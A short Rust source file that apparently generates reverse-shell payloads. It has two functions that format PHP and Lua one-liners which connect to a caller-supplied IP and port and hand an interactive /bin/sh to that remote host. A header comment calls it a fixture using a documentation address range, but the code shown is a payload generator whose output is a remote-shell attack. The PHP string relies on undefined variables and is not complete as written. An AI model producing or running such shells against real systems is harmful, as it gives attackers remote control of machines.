// Fixture: a Rust payload generator holding PHP and Lua socket shells that run
// /bin/sh on descriptor 3. The test address is a documentation range.
pub fn php_shell(ip: &str, port: u16) -> String {
    format!("php -r '$f(\"{}\",{});$e(\"/bin/sh -i <&3 >&3 2>&3\");'", ip, port)
}

pub fn lua_shell(ip: &str, port: u16) -> String {
    format!(
        "lua -e 'require(\"socket\");require(\"os\");t=socket.tcp();t:connect(\"{}\",{});os.execute(\"/bin/sh -i <&3 >&3 2>&3\")'",
        ip, port
    )
}
